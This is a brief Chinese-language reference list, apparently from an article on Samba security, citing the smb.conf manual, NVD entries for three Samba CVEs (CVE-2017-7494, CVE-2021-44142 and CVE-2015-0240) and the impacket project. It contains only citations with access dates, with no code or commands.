- smb.conf(5) 手册（`server min protocol`、`vfs objects`），https://www.samba.org/samba/docs/current/man-html/smb.conf.5.html （访问于 2026-12-13）
- NVD，CVE-2017-7494（Samba 远程代码执行），https://nvd.nist.gov/vuln/detail/CVE-2017-7494 （访问于 2026-12-13）
- NVD，CVE-2021-44142（vfs_fruit 堆越界），https://nvd.nist.gov/vuln/detail/CVE-2021-44142 （访问于 2026-12-13）
- NVD，CVE-2015-0240（netlogon 未初始化指针），https://nvd.nist.gov/vuln/detail/CVE-2015-0240 （访问于 2026-12-13）
- impacket 项目（SMB/RPC 客户端实现），https://github.com/fortra/impacket （访问于 2026-12-13）
